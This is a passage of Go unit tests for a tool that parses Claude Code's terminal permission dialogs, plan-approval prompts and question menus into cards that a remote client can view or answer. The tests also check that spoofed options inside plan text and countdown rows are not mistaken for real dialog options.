	if v := viewPrompt(sc); v == nil || v.Title != "" || v.Kind != "permission" {
		t.Errorf("view card of a cut dialog = %+v", v)
	}
	// Scrolled on, it is another dialog for a promptId.
	if other := readClaudeScreen("\r\n" + cutWriteScreen(38)); other.sig == sc.sig {
		t.Error("same signature for another screen")
	}

	t.Run("an edge above the search bound", func(t *testing.T) {
		s := strings.Repeat("─", 40) + "\n Create file\n" + cutWriteScreen(claudeMaxDialogRows+2)
		if sc := readClaudeScreen(s); sc.prompt != nil {
			t.Errorf("%+v", sc.prompt)
		}
	})
	t.Run("no question above the options", func(t *testing.T) {
		s := strings.Replace(cutWriteScreen(5), "?", ".", 1)
		if sc := readClaudeScreen(s); sc.prompt != nil {
			t.Errorf("%+v", sc.prompt)
		}
	})
	t.Run("a question of AskUserQuestion", func(t *testing.T) {
		s := " ☐ Size\n\n Which size do you want?\n\n ❯ 1. Small\n   2. Large\n   3. Type something.\n\n Enter to select · ↑/↓ to navigate · Esc to cancel\n"
		if sc := readClaudeScreen(s); sc.prompt != nil {
			t.Errorf("%+v", sc.prompt)
		}
	})
	t.Run("numbering not from 1", func(t *testing.T) {
		s := strings.Replace(strings.Replace(cutWriteScreen(5), "1. ", "3. ", 1), "2. ", "4. ", 1)
		if sc := readClaudeScreen(s); sc.prompt != nil {
			t.Errorf("%+v", sc.prompt)
		}
	})
}

func TestBlockCountdownIsNotPartOfTheDialog(t *testing.T) {
	b, err := os.ReadFile("testdata/claude/screens/2.1.286-permission-bash.txt")
	if err != nil {
		t.Fatal(err)
	}
	const question = "\x1b[39m Do you want to proceed?"
	if !strings.Contains(string(b), question) {
		t.Fatal("fixture changed")
	}
	countdown := func(rows string) string {
		return strings.Replace(string(b), question, "\x1b[38;5;220m"+rows+"\x1b[39m\n\n\n"+question, 1)
	}
	plain := readClaudeScreen(string(b))
	if plain.prompt == nil || plain.prompt.Kind != "permission" || plain.prompt.AutoBlock {
		t.Fatalf("%+v", plain)
	}
	first := readClaudeScreen(countdown(" ⚠ Claude Code will automatically block this request in 0:36, to avoid holding up an unattended session"))
	for _, rows := range []string{
		" ⚠ Claude Code will automatically block this request in 0:35, to avoid holding up an unattended session",
		" ⚠ Claude Code will automatically block this request in 0:34, to avoid holding up an unattended session",
		" ⚠️ Claude Code will automatically block this request in 1:00, to avoid holding up an unattended session",
		// Claude Code's other wording of the time.
		" ⚠ Claude Code will automatically block this request in about 35 seconds, to avoid holding up an unattended session",
		" ⚠ Claude Code will automatically block this request in about 1 second, to avoid holding up an unattended session",
		" ⚠ Claude Code will automatically block this request in about 2 minutes, to avoid holding up an unattended session",
		// A narrow pane wraps it.
		" ⚠ Claude Code will automatically block this request in 0:09, to\n avoid holding up an unattended\n session",
	} {
		sc := readClaudeScreen(countdown(rows))
		if sc.prompt == nil || sc.prompt.Kind != "permission" || !sc.prompt.AutoBlock {
			t.Fatalf("%q: %+v", rows, sc)
		}
		// The same dialog every second: a promptId stays answerable and the
		// card keeps its scroll.
		if sc.prompt.Body != plain.prompt.Body || sc.prompt.Title != plain.prompt.Title || labels(sc.prompt) != labels(plain.prompt) {
			t.Errorf("%q: body changed: %q", rows, sc.prompt.Body)
		}
		if !strings.Contains(rows, "\n") && sc.sig != first.sig {
			t.Errorf("%q: signature changed", rows)
		}
	}

	t.Run("the same words in the command are shown", func(t *testing.T) {
		row := "Claude Code will automatically block this request in 0:35, to avoid holding up an unattended session"
		s := strings.Replace(string(b), "\x1b[39m touch scratch-one.txt", "\x1b[39m touch scratch-one.txt\n "+row, 1)
		sc := readClaudeScreen(s)
		if sc.prompt == nil || !strings.Contains(sc.prompt.Body, row) || sc.sig == plain.sig || sc.prompt.AutoBlock {
			t.Errorf("%+v", sc.prompt)
		}
	})
	t.Run("not right above the question", func(t *testing.T) {
		rows := []screenLine{
			{text: " ⚠ Claude Code will automatically block this request in 0:35, to avoid holding up an unattended session"},
			{text: " echo hi"},
			{text: " Do you want to proceed?"},
			{text: " ❯ 1. Yes"},
		}
		if got, found := withoutBlockCountdown(rows); len(got) != len(rows) || found {
			t.Errorf("dropped: %+v", got)
		}
		rows[1] = screenLine{text: ""}
		rows[3] = screenLine{text: "   2. No"}
		if got, found := withoutBlockCountdown(rows); len(got) != len(rows) || found {
			t.Errorf("dropped above option 2: %+v", got)
		}
		rows[3] = screenLine{text: " ❯ 1. Yes"}
		if got, found := withoutBlockCountdown(rows); len(got) != 3 || !found {
			t.Errorf("kept: %+v", got)
		}
	})
}

// A rule of '─' at column 0 inside a cut dialog's text is taken for its top
// edge: the row under it, part of the file to write, is never the title a
// view-only card keeps.
func TestCutDialogColumnZeroRuleTitleHiddenFromView(t *testing.T) {
	rows := strings.SplitAfter(cutWriteScreen(20), "\r\n")
	inject := strings.Repeat("─", 12) + "\r\n SECRET-ROW-FROM-THE-FILE\r\n"
	sc := readClaudeScreen(strings.Join(rows[:5], "") + inject + strings.Join(rows[5:], ""))
	if sc.prompt == nil {
		t.Fatal("no prompt read")
	}
	v := viewPrompt(sc)
	if v == nil || v.Kind != "permission" {
		t.Fatalf("view card = %+v", v)
	}
	if strings.Contains(v.Title, "SECRET-ROW") {
		t.Errorf("view card title = %q", v.Title)
	}
}

// A known header under the top edge stays the view card's title.
func TestDialogHeaderKeptForView(t *testing.T) {
	b, err := os.ReadFile("testdata/claude/screens/2.1.286-permission-bash.txt")
	if err != nil {
		t.Fatal(err)
	}
	if v := viewPrompt(readClaudeScreen(string(b))); v == nil || v.Title != "Bash command" {
		t.Errorf("view card = %+v", v)
	}
}

// A "/" popup taller than the statusline allowance: the box takes the typed
// command only when the popup points at that same command, since Enter runs
// the one under the pointer.
func TestReadClaudeScreenCommandPopup(t *testing.T) {
	rule := strings.Repeat("─", 60)
	screen := func(draft, pointed string) string {
		rows := []string{rule, "❯ " + draft, rule}
		for _, c := range []string{"/export", "/exit", "/extra-usage", "/context", "/next"} {
			mark := "  "
			if c == pointed {
				mark = "❯ "
			}
			rows = append(rows, "  "+mark+c+"                Some description", "                          wrapped onto a second row")
		}
		return strings.Join(rows, "\n")
	}
	tests := []struct {
		name, draft, pointed, input, want string
	}{
		{"pointer on the typed command", "/exit", "/exit", inputDraft, "/exit"},
		{"pointer on another command", "/ex", "/export", inputNone, ""},
		{"no pointer", "/exit", "", inputNone, ""},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			sc := readClaudeScreen(screen(tt.draft, tt.pointed))
			if sc.input != tt.input || sc.draft != tt.want {
				t.Errorf("input=%q draft=%q, want %q %q", sc.input, sc.draft, tt.input, tt.want)
			}
		})
	}
	// Popup rows with no box above their border, or with no border at all,
	// are no input box.
	popup := strings.SplitN(screen("/exit", "/exit"), "\n", 3)[2]
	for name, capture := range map[string]string{
		"no box above": "some output\n" + rule + "\n" + popup,
		"no border":    strings.SplitN(popup, "\n", 2)[1],
	} {
		t.Run(name, func(t *testing.T) {
			if sc := readClaudeScreen(capture); sc.input != inputNone {
				t.Errorf("input=%q draft=%q, want none", sc.input, sc.draft)
			}
		})
	}
}

// A single multiSelect question (2.1.339) is sent from its Submit row: known
// only with that row on screen, and which row the pointer is on.
func TestSingleMultiSelectSubmitRow(t *testing.T) {
	for name, on := range map[string]bool{
		"2.1.339-ask-multi-single":            false,
		"2.1.339-ask-multi-single-toggled":    false,
		"2.1.339-ask-multi-single-submit-row": true,
	} {
		p := readScreen(t, name).prompt
		if p == nil || !p.submitRow || p.onSubmitRow != on || len(p.Steps) != 0 {
			t.Errorf("%s = %+v", name, p)
		}
	}
	if p := readScreen(t, "2.1.339-ask-wizard-multi-tab").prompt; p == nil || p.submitRow {
		t.Errorf("a multiSelect tab moves on with Right alone: %+v", p)
	}
	// Without its Submit row (a pane too short to show it) it is left to the terminal.
	cut := strings.Replace(fixtureText(t, "2.1.339-ask-multi-single"), "Submit", "", 1)
	if p := readClaudeScreen(cut).prompt; p == nil || p.Kind != "unsupported" {
		t.Errorf("no Submit row = %+v", p)
	}
}

// Claude Code writes the permission dialog's hints in lower case in later
// versions, "esc to cancel" last; a row of text that only ends so is not one.
func TestClaudePermissionLowercaseFooter(t *testing.T) {
	rule := strings.Repeat("─", 80)
	dash := strings.Repeat("╌", 80)
	s := rule + "\n" +
		" Bash command\n" +
		" Commit the merge and push the feature branch\n\n" +
		" " + dash + "\n" +
		"  git commit -q -F - <<'EOF' && git log --oneline -2 && git push -u tyd feature/gkc-hash-code 2>&1 | tail -3\n" +
		"  gkc-hash-code: Merge develop and tag its 15 new files (#2226)\n\n" +
		"  Resolve AppContainer+Recovery.swift with develop's content plus the hash line, and add the hash\n" +
		"  by hand to the .py and .swift files develop added since the tagging run.\n\n" +
		"  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>\n" +
		"  EOF\n" +
		" " + dash + "\n\n" +
		" Text after the heredoc start on the same line cannot be statically analyzed\n" +
		" Rule Bash(git push:*) from shared project settings overrides auto mode.\n" +
		" /permissions to let auto mode decide\n\n" +
		" Do you want to proceed?\n" +
		" ❯ 1. Yes\n" +
		"   2. No\n\n" +
		" tab to amend · ctrl+x r to report unwanted prompt · esc to cancel\n"
	sc := readClaudeScreen(s)
	if sc.prompt == nil || sc.prompt.Kind != "permission" || sc.prompt.Title != "Bash command" {
		t.Fatalf("prompt = %+v", sc.prompt)
	}
	if o := sc.prompt.Options; len(o) != 2 || o[0].Label != "Yes" || o[1].Label != "No" {
		t.Fatalf("options = %+v", o)
	}
	if !strings.HasSuffix(sc.prompt.Body, "Do you want to proceed?") {
		t.Fatalf("body = %q", sc.prompt.Body)
	}
	for _, row := range []string{"you can press esc to cancel", "esc to cancel · now"} {
		if isDialogFooter(row) {
			t.Errorf("%q taken for a footer", row)
		}
	}
}

// Claude Code 2.1.348 draws the session's title under an open dialog's
// footer. Both screens were recorded there, the first with its colours.
func TestReadClaudeScreenSessionTitleRow(t *testing.T) {
	for name, want := range map[string]struct{ title, options, body string }{
		"2.1.348-permission-edit-titled": {"Edit file",
			"1. Yes | 2. Yes, and switch to accept edits (auto-approve file edits and common file commands) for this session (shift+tab) | 3. No",
			"note.txt\n1 -colour: red\n1 +colour: blue\nDo you want to make this edit to note.txt?"},
		"2.1.348-permission-read-titled": {"Read file",
			"1. Yes | 2. Yes, allow reading from /home/user/.claude/plans during this session | 3. No",
			"Reading Plan(/home/user/.claude/plans/note.txt)\nDo you want to proceed?"},
	} {
		sc := readScreen(t, name)
		p := sc.prompt
		if p == nil || p.Kind != "permission" || p.Title != want.title || labels(p) != want.options || p.Body != want.body || p.pointer != 1 {
			t.Errorf("%s = %+v", name, p)
			continue
		}
		// The title is no part of the dialog: one given while it is open
		// leaves it the same.
		text := strings.TrimRight(fixtureText(t, name), "\r\n")
		untitled := readClaudeScreen(text[:strings.LastIndex(text, "\n")])
		if untitled.prompt == nil || untitled.sig != sc.sig {
			t.Errorf("%s: the title row changed the dialog: %+v", name, untitled.prompt)
		}
	}
}

func plainRows(t *testing.T, name string) []string {
	t.Helper()
	var rows []string
	for _, l := range parseScreen(fixtureText(t, name)) {
		rows = append(rows, l.text)
	}
	return rows
}

// Only that very row is set aside, right under a footer.
func TestSessionTitleRowLookalikes(t *testing.T) {
	rows := plainRows(t, "2.1.348-permission-edit-titled")
	n := len(rows) - 1
	row, body := rows[n], strings.Join(rows[:n], "\n")
	if !strings.HasSuffix(row, "─ replace-red-with-blue ─") || readClaudeScreen(body+"\n"+row).prompt == nil {
		t.Fatalf("fixture ends in %q", row)
	}
	width := cellWidth(row)
	titled := func(title string, w int) string {
		return strings.Repeat("─", w-cellWidth(title)-3) + " " + title + " ─"
	}
	if p := readClaudeScreen(body + "\n" + titled("sửa màu 変更", width)).prompt; p == nil || p.Kind != "permission" {
		t.Errorf("another title = %+v", p)
	}
	for name, tail := range map[string]string{
		"narrower than the dialog": titled("replace-red-with-blue", width-1),
		"wider than the dialog":    titled("replace-red-with-blue", width+1),
		"indented":                 " " + titled("replace-red-with-blue", width-1),
		"no closing rule":          strings.TrimSuffix(row, " ─"),
		"a longer closing rule":    strings.Repeat("─", width-8) + " abc ───",
		"two titles":               strings.Repeat("─", width-10) + " ab ─ cd ─",
		"no title":                 strings.Repeat("─", width),
		"text":                     "replace-red-with-blue",
		"a blank row between":      "\n" + row,
		"twice":                    row + "\n" + row,
		"output under it":          row + "\nlater",
		"a blank row and output":   row + "\n\n● later",
	} {
		if sc := readClaudeScreen(body + "\n" + tail); sc.prompt != nil || sc.input != inputNone {
			t.Errorf("%s = %+v", name, sc.prompt)
		}
	}
	// The same row over the input box is the box's border: text above it that
	// reads as a dialog is none.
	box := body + "\n" + row + "\n❯ \n" + strings.Repeat("─", width) + "\n  status"
	if sc := readClaudeScreen(box); sc.prompt != nil || sc.input != inputEmpty {
		t.Errorf("over the input box = %+v", sc)
	}
	// Without a footer above it: plain output, numbered rows, the Submit tab
	// Claude Code draws with no footer.
	for name, above := range map[string]string{
		"output":     "● Here are the steps:\n  1. Yes\n  2. No",
		"no footer":  strings.Join(rows[:n-2], "\n"),
		"prose":      strings.Join(rows[:n-1], "\n") + "\n press esc to cancel it",
		"submit tab": strings.Join(plainRows(t, "2.1.286-ask-wizard-submit"), "\n"),
	} {
		w := width
		if name == "submit tab" {
			for _, l := range strings.Split(above, "\n") {
				if isBareRule(l) {
					w = cellWidth(l)
				}
			}
		}
		if sc := readClaudeScreen(above + "\n" + titled("a-title", w)); sc.prompt != nil {
			t.Errorf("%s = %+v", name, sc.prompt)
		}
	}
	// A dialog taller than the pane: the row is as wide as any other.
	var cut []string
	for _, l := range parseScreen(cutWriteScreen(30)) {
		cut = append(cut, l.text)
	}
	tall := strings.Join(cut, "\n")
	if p := readClaudeScreen(tall + "\n" + titled("a-title", 200)).prompt; p == nil || p.Kind != "permission" || !strings.HasPrefix(p.Body, "…") {
		t.Errorf("cut dialog = %+v", p)
	}
	if p := readClaudeScreen(tall + "\n" + titled("a-title", 12)).prompt; p != nil {
		t.Errorf("cut dialog over a narrow row = %+v", p)
	}
}

// The approval of a plan. 2.1.348 was recorded on tmux, where the digit 2 was
// seen to approve; its footer offers Esc. 2.1.278's does not.
func TestReadClaudeScreenPlanApproval(t *testing.T) {
	sc := readScreen(t, "2.1.348-plan-approval")
	p := sc.prompt
	if p == nil || sc.sig == "" || p.Kind != "permission" || p.Title != "Ready to code?" || p.textTitle || p.pointer != 1 ||
		labels(p) != "1. Yes, auto-accept edits | 2. Yes, manually approve edits" ||
		p.Body != "Here is Claude's plan:\n\nPlan: Edit note.txt to replace all instances of \"red\" with \"blue\".\n\nWould you like to proceed?" {
		t.Fatalf("plan = %+v", p)
	}
	if p.FreeText != nil || p.moveThenEnter || p.arrowSelect || p.Options[0].Grants {
		t.Errorf("plan = %+v", p)
	}
	old := readScreen(t, "collie-2.1.278-plan-approval--w82").prompt
	if old == nil || old.Kind != "unsupported" || old.Title != "Ready to code?" || len(old.Options) != 0 ||
		!strings.HasPrefix(old.Body, "Here is Claude's plan:\nAdd a fourth line to docs/lab-notes.md\n\nContext:") ||
		!strings.HasSuffix(old.Body, "Would you like to proceed?") {
		t.Errorf("2.1.278 = %+v", old)
	}

	rows := plainRows(t, "2.1.348-plan-approval")
	screen := strings.Join(rows, "\n")
	edit := func(pairs ...string) string {
		t.Helper()
		out := screen
		for i := 0; i < len(pairs); i += 2 {
			if !strings.Contains(out, pairs[i]) {
				t.Fatalf("fixture lacks %q", pairs[i])
			}
			out = strings.Replace(out, pairs[i], pairs[i+1], 1)
		}
		return out
	}
	width := cellWidth(rows[3])
	rule := strings.Repeat("─", width)
	footer := rows[len(rows)-1]
	foot := strings.TrimSuffix(footer, " · esc to cancel")

	for name, tc := range map[string]struct{ screen, options string }{
		"with the session's title": {screen + "\n" + strings.Repeat("─", width-10) + " a-title ─", "1. Yes, auto-accept edits | 2. Yes, manually approve edits"},
		"the pointer on another":   {edit(" ❯ 1.", "   1.", "   2. Yes", " ❯ 2. Yes"), "1. Yes, auto-accept edits | 2. Yes, manually approve edits"},
		"auto mode and no":         {edit("Yes, auto-accept edits", "Yes, and use auto mode", "   3. Tell", "   3. No, keep planning\n   4. Tell"), "1. Yes, and use auto mode | 2. Yes, manually approve edits | 3. No, keep planning"},
		"a wrapped footer":         {edit(footer, " ctrl+g to edit in Vim ·\n ~/.claude/plans/a-b.md · esc to\n cancel"), "1. Yes, auto-accept edits | 2. Yes, manually approve edits"},
		"esc alone on a row":       {edit(footer, foot+" ·\n esc to cancel"), "1. Yes, auto-accept edits | 2. Yes, manually approve edits"},
	} {
		if p := readClaudeScreen(tc.screen).prompt; p == nil || p.Kind != "permission" || p.Title != "Ready to code?" || labels(p) != tc.options {
			t.Errorf("%s = %+v", name, p)
		}
	}
	if readClaudeScreen(edit(" ❯ 1.", "   1.", "   2. Yes", " ❯ 2. Yes")).sig != readClaudeScreen(screen).sig {
		t.Error("the pointer changed the signature")
	}
	if readClaudeScreen(edit("note.txt", "other.txt")).sig == readClaudeScreen(screen).sig {
		t.Error("another plan has the same signature")
	}

	// Taller than the pane: the card says the plan's start is off the screen.
	cut := strings.Join(rows[8:], "\n")
	if p := readClaudeScreen(cut).prompt; p == nil || p.Kind != "permission" || p.Title != "Ready to code?" || !strings.HasPrefix(p.Body, "…\nPlan: Edit note.txt") {
		t.Errorf("cut plan = %+v", p)
	}

	// A card all the same, never one to answer.
	for name, s := range map[string]string{
		"no esc in the footer":        edit(" · esc to cancel", ""),
		"pointer on the free text":    edit(" ❯ 1.", "   1.", "   3. Tell", " ❯ 3. Tell"),
		"no pointer":                  edit(" ❯ 1.", "   1."),
		"two pointers":                edit("   2. Yes", " ❯ 2. Yes"),
		"text typed in the free text": edit("Tell Claude what to change", "Use green instead"),
		"more typed under it":         edit("shift+tab to approve with this feedback", "and green"),
		"no free text":                edit("\n   3. Tell Claude what to change\n      shift+tab to approve with this feedback", ""),
		"an option not known":         edit("Yes, manually approve edits", "No, refine with Ultraplan in a cloud session"),
		"a plain yes":                 edit("Yes, auto-accept edits", "Yes"),
		"numbering not from 1":        edit("❯ 1.", "❯ 4."),
		"another dialog's title":      edit("Ready to code?", "Something else"),
		"an edge inside the plan":     edit(" Plan: Edit", rule+"\n Plan: Edit"),
		"no plan and no edge":         strings.Join(rows[11:], "\n"),
	} {
		p := readClaudeScreen(s).prompt
		if p == nil || p.Kind != "unsupported" || p.Title != "Ready to code?" || len(p.Options) != 0 || !strings.HasSuffix(p.Body, "Would you like to proceed?") {
			t.Errorf("%s = %+v", name, p)
		}
	}

	// What the plan says is never an option: only the rows under the last
	// edge are read.
	fake := edit(" Plan: Edit", " Would you like to proceed?\n\n ❯ 1. Yes, delete all\n   2. Yes, b\n\n ctrl+g to edit in Vim · a.md · esc to cancel\n Plan: Edit")
	if p := readClaudeScreen(fake).prompt; p == nil || labels(p) != "1. Yes, auto-accept edits | 2. Yes, manually approve edits" || !strings.Contains(p.Body, "1. Yes, delete all") {
		t.Errorf("options inside the plan = %+v", p)
	}

	// Not that dialog.
	for name, s := range map[string]string{
		"output below":        screen + "\nlater",
		"blank row, output":   screen + "\n\n● later",
		"another question":    edit("Would you like to proceed?", "Pick one"),
		"no edge":             strings.ReplaceAll(screen, rule, ""),
		"indented edge":       strings.ReplaceAll(screen, rule, " "+rule),
		"options only quoted": "● Ready to code?\n  Would you like to proceed?\n  1. Yes, a\n  2. Yes, b\n\n" + footer,
		"another footer":      edit("ctrl+g to edit in Vim", "see"),
		"a narrow title row":  screen + "\n" + strings.Repeat("─", width-11) + " a-title ─",
	} {
		if sc := readClaudeScreen(s); sc.prompt != nil || sc.input != inputNone {
			t.Errorf("%s = %+v", name, sc.prompt)
		}
	}
	boxed := screen + "\n\n" + rule + "\n❯ \n" + rule + "\n  status"
	if sc := readClaudeScreen(boxed); sc.prompt != nil || sc.input != inputEmpty {
		t.Errorf("above an input box = %+v", sc)
	}
}

// A plan is approved by a person only, with the digit of the option picked:
// the CLI and a grant cannot, a view-only client reads its title alone.
func TestPlanApprovalAnswers(t *testing.T) {
	shortConfirm(t)
	plan := fixtureText(t, "2.1.348-plan-approval")
	read := readClaudeScreen(plan).prompt
	if read == nil {
		t.Fatal("no card")
	}
	p := *read
	for choice, want := range map[string]bool{"1": false, "2": false, "3": false, `"cancel"`: true} {
		if got := cliMayChoose(p, json.RawMessage(choice)); got != want {
			t.Errorf("CLI may choose %s = %v", choice, got)
		}
	}
	if v := viewCard(p); v.Title != "Ready to code?" || v.Body != "" || v.Options != nil {
		t.Errorf("view-only card = %+v", v)
	}

	f := newFakeWriter()
	f.session.Status = "blocked"
	f.screen = plan
	f.onKeys = func(f *fakeWriter, _ []string) { f.setScreen(boxScreen("")) }
	mux := agentMux(f)
	get := func() map[string]any {
		t.Helper()
		rec := httptest.NewRecorder()
		mux.ServeHTTP(rec, httptest.NewRequest(http.MethodGet, "/api/mux/panes/0/agent/prompt", nil))
		var out struct{ Prompt map[string]any }
		if err := json.Unmarshal(rec.Body.Bytes(), &out); err != nil || out.Prompt == nil {
			t.Fatalf("prompt = %d %s", rec.Code, rec.Body)
		}
		return out.Prompt
	}
	card := get()
	if card["kind"] != "permission" || card["promptId"] == nil {
		t.Fatalf("card = %v", card)
	}
	// The option that takes text is not one to send.
	if code, out := postJSON(t, mux, "/api/mux/panes/0/agent/answer", map[string]any{"promptId": card["promptId"], "choice": 3}); code != http.StatusBadRequest || len(f.keys) != 0 {
		t.Errorf("choice 3 = %d %v, keys %v", code, out, f.keys)
	}
	if code, out := postJSON(t, mux, "/api/mux/panes/0/agent/answer", map[string]any{"promptId": get()["promptId"], "choice": 2}); code != http.StatusNoContent {
		t.Fatalf("choice 2 = %d %v", code, out)
	}
	if len(f.keys) != 1 || len(f.keys[0]) != 1 || f.keys[0][0] != "2" {
		t.Errorf("keys = %v", f.keys)
	}
}

// Every dialog of Claude Code 2.1.351 recorded, in both renderers.
func TestReadClaudeScreen2_1_351(t *testing.T) {
	const bash = "1. Yes | 2. Yes, and always allow access to | 3. Yes, and switch to auto mode · auto mode handles these prompts for you | 4. No"
	const plan = "1. Yes, and use auto mode | 2. Yes, manually approve edits"
	const sizes = "1. Small | 2. Medium | 3. Large"
	for name, want := range map[string]struct {
		kind, title, options string
		free                 bool
	}{
		"permission-bash": {"permission", "Bash command",
			"1. Yes | 2. Yes, and always allow access to /home/user/projects/neutral-folder/for/dialog/test/work from | 3. Yes, and switch to auto mode · auto mode handles these prompts for you | 4. No", false},
		"permission-bash-narrow": {"permission", "Bash command",
			"1. Yes | 2. Yes, and always allow access to | 3. Yes, and switch to auto mode · auto | 4. No", false},
		"permission-bash-short":         {"permission", "Do you want to proceed?", bash, false},
		"permission-bash-scrolled-away": {"unsupported", "Waiting for your answer", "", false},
		"permission-write-titled": {"permission", "Create file",
			"1. Yes | 2. Yes, and switch to accept edits (auto-approve file edits and common file commands) for this | 3. No", false},
		"permission-edit-titled": {"permission", "Edit file",
			"1. Yes | 2. Yes, and switch to accept edits (auto-approve file edits and common file commands) for this | 3. No", false},
		"trust-folder-narrow":           {"trust", "Accessing workspace:", "1. No, exit | 2. Yes, I trust this folder", false},
		"model-picker":                  {"unsupported", "Select model", "", false},
		"model-picker-narrow":           {"unsupported", "Select model", "", false},
		"ask-multi-single":              {"multiselect", "Extras", "1. Milk | 2. Sugar | 3. Lemon", true},
		"ask-multi-single-free-pointer": {"unsupported", "Extras", "", false},
		"ask-wizard-titled-narrow":      {"select", "Which size do you want?", sizes, true},
		"ask-wizard-titled-submit":      {"select", "Size:    Small", "1. Submit answers | 2. Cancel", false},
		"ask-wizard-submit-short":       {"unsupported", "Waiting for your answer", "", false},
		"ask-wizard-cut-list":           {"unsupported", "Which size do you want?", "", false},
		"ask-wizard-free-pointer":       {"unsupported", "Which size do you want?", "", false},
		"ask-wizard-free-typed":         {"unsupported", "Which size do you want?", "", false},
		"ask-wizard-free-typed-narrow":  {"unsupported", "Which size do you want?", "", false},
		"plan-fullscreen-start":         {"permission", "Ready to code?", plan, false},
		"plan-fullscreen-middle":        {"permission", "Ready to code?", plan, false},
		"plan-fullscreen-end":           {"permission", "Ready to code?", plan, false},
		"plan-fullscreen-free-pointer":  {"unsupported", "Ready to code?", "", false},
		"plan-fullscreen-cut-options":   {"unsupported", "Ready to code?", "", false},
		"plan-fullscreen-titled":        {"permission", "Ready to code?", plan, false},
		"plan-fullscreen-titled-narrow": {"permission", "Ready to code?", plan, false},
		"plan-fullscreen-short":         {"permission", "Ready to code?", plan, false},
		"plan-classic-tall":             {"permission", "Ready to code?", plan, false},
	} {
		sc := readScreen(t, "2.1.351-"+name)
		p := sc.prompt
		if p == nil || sc.sig == "" || sc.input != inputNone || p.Kind != want.kind || p.Title != want.title || labels(p) != want.options || (p.FreeText != nil) != want.free {
			t.Errorf("%s = %+v", name, p)
			continue
		}
		for _, o := range p.Options {
			if strings.Contains(o.Detail, "more line") {
				t.Errorf("%s: option %d took Claude Code's count of hidden rows: %q", name, o.Index, o.Detail)
			}
		}
		if p.Kind == "unsupported" && p.Title != "Ready to code?" && viewCard(*p).Title == p.Title && p.textTitle {
			t.Errorf("%s: a text title shown to a view-only client", name)
		}
	}
	// The text typed for a question is read back, so an answer can be confirmed.
	if p := readScreen(t, "2.1.351-ask-wizard-free-pointer").prompt; p.free != (freeField{4, "Type something else", true, false}) || p.pointer != 4 {
		t.Errorf("free text = %+v, pointer %d", p.free, p.pointer)
	}
	for _, name := range []string{"2.1.351-ask-wizard-free-typed", "2.1.351-ask-wizard-free-typed-narrow"} {
		if p := readScreen(t, name).prompt; p.free.value != "a pinch" || p.free.empty {
			t.Errorf("%s = %+v", name, p.free)
		}
	}
	if b := readScreen(t, "2.1.351-permission-bash-short").prompt.Body; !strings.HasPrefix(b, "…\n") || strings.Contains(b, "more lines") {
		t.Errorf("short permission body = %q", b)
	}
}

// The part of the plan in view, "…" at each end where it is cut.
func TestFullscreenPlanBody(t *testing.T) {
	const question = "\n\nWould you like to proceed?"
	for name, want := range map[string][2]string{
		"plan-fullscreen-start":         {"Here is Claude's plan:\n\nPlan: Create 60 Text Files\n", "\n7. Create file-7.txt\n…" + question},
		"plan-fullscreen-middle":        {"…\n│ Naming pattern │", "\n21. Create file-21.txt\n…" + question},
		"plan-fullscreen-end":           {"…\n39. Create file-39.txt\n", "confirm the output is 60." + question},
		"plan-fullscreen-titled":        {"Here is Claude's plan:\n\nContext: ", "\n   exists with ls." + question},
		"plan-fullscreen-titled-narrow": {"Here is Claude's plan:\n\nContext: ", "\n   exists with ls." + question},
		"plan-fullscreen-short":         {"…", "…" + question},
		"plan-classic-tall":             {"…\n22. Create file-22.txt\n", "confirm it prints 45." + question},
	} {
		b := readScreen(t, "2.1.351-"+name).prompt.Body
		if !strings.HasPrefix(b, want[0]) || !strings.HasSuffix(b, want[1]) || strings.ContainsAny(b, "↑↓╌▔") {
			t.Errorf("%s = %q", name, b)
		}
	}
	// Scrolled, it is another card: one read before is not answered unseen.
	if readScreen(t, "2.1.351-plan-fullscreen-start").sig == readScreen(t, "2.1.351-plan-fullscreen-middle").sig {
		t.Error("the scrolled plan has the same signature")
	}
}

func TestFullscreenPlanLookalikes(t *testing.T) {
	rows := plainRows(t, "2.1.351-plan-fullscreen-start")
	screen := strings.Join(rows, "\n")
	edit := func(pairs ...string) string {
		t.Helper()
		out := screen
		for i := 0; i < len(pairs); i += 2 {
			if !strings.Contains(out, pairs[i]) {
				t.Fatalf("fixture lacks %q", pairs[i])
			}
			out = strings.Replace(out, pairs[i], pairs[i+1], 1)
		}
		return out
	}
	frame := strings.Repeat("▔", 100)
	edge := "  " + strings.Repeat("─", 96)
	dash := "  " + strings.Repeat("╌", 96)
	arrow := strings.Repeat(" ", 3)
	const all = "1. Yes, and use auto mode | 2. Yes, manually approve edits"
	if p := readClaudeScreen(screen).prompt; p == nil || labels(p) != all {
		t.Fatalf("plain rows = %+v", p)
	}

	// A card all the same, never one to answer.
	for name, s := range map[string]string{
		"another title":               edit("Ready to code?", "Something else"),
		"no arrow where it is cut":    strings.Replace(screen, "↓", "", 1),
		"the arrow in another column": strings.Replace(screen, arrow+"↓", "↓", 1),
		"an option not known":         edit("Yes, manually approve edits", "Delete everything"),
		"a plain yes":                 edit("Yes, and use auto mode", "Yes"),
		"pointer on the free text":    edit("   ❯ 1.", "     1.", "     3. Tell", "   ❯ 3. Tell"),
		"no pointer":                  edit("   ❯ 1.", "     1."),
		"two pointers":                edit("     2. Yes", "   ❯ 2. Yes"),
		"text typed":                  edit("Tell Claude what to change", "Use green"),
		"no esc in the footer":        edit(" · esc to cancel", ""),
	} {
		p := readClaudeScreen(s).prompt
		if p == nil || p.Kind != "unsupported" || p.Title != "Ready to code?" || len(p.Options) != 0 {
			t.Errorf("%s = %+v", name, p)
		}
	}

	// Not that dialog.
	for name, s := range map[string]string{
		"no frame":                    edit(frame, ""),
		"an indented frame":           edit(frame, " "+frame[:len(frame)-len("▔")]),
		"a narrower frame":            edit(frame, strings.Repeat("▔", 99)),
		"a wider frame":               edit(frame, strings.Repeat("▔", 101)),
		"no edge":                     edit(edge, ""),
		"an edge one column off":      edit(edge, " "+strings.Repeat("─", 97)),
		"a rule at column 0 between":  edit("   Steps", strings.Repeat("─", 100)+"\n   Steps"),
		"output at column 0 in it":    edit("   Steps", "Steps"),
		"output at column 2 in it":    edit("   Steps", "  Steps"),
		"another question":            edit("Would you like to proceed?", "Pick one"),
		"another footer":              edit("ctrl+g to edit in VS Code", "see"),
		"output below":                screen + "\n● later",
		"a title row of another size": screen + "\n" + strings.Repeat("─", 80) + " a-title ─",
		"hidden rows in the pane":     edit("\n\n   ctrl+g", "\n ↑ 3 more lines\n   ctrl+g"),
		"quoted in an answer":         "● " + strings.Join(rows, "\n  "),
	} {
